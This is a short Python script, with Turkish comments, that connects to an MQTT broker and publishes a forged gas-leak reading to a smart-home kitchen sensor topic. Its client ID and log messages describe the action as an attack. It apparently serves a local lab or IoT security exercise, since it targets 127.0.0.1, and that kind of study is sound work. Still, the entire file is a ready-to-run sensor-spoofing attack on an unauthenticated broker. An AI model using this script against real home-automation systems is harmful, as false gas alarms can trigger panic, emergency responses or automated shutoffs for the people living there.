import time
import json
import paho.mqtt.client as mqtt

BROKER = "127.0.0.1"
PORT = 1883
TOPIC = "smart_home/kitchen/gas"

def run_attack():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="attacker_gas")
    client.connect(BROKER, PORT, 60)
    
    # 300 ppm eşiğini aşan sahte tehlikeli gaz verisi
    payload = {
        "device_id": "gas_sensor_kitchen",
        "gas_ppm": 750,
        "status": "GAS_LEAK_DETECTED"
    }
    
    print(f"[SALDIRI] Sahte tehlikeli gaz verisi gonderiliyor: {TOPIC}")
    client.publish(TOPIC, json.dumps(payload))
    time.sleep(1)
    client.disconnect()
    print("[SALDIRI] Gaz saldiri paketi gonderildi.")

if __name__ == "__main__":
    run_attack()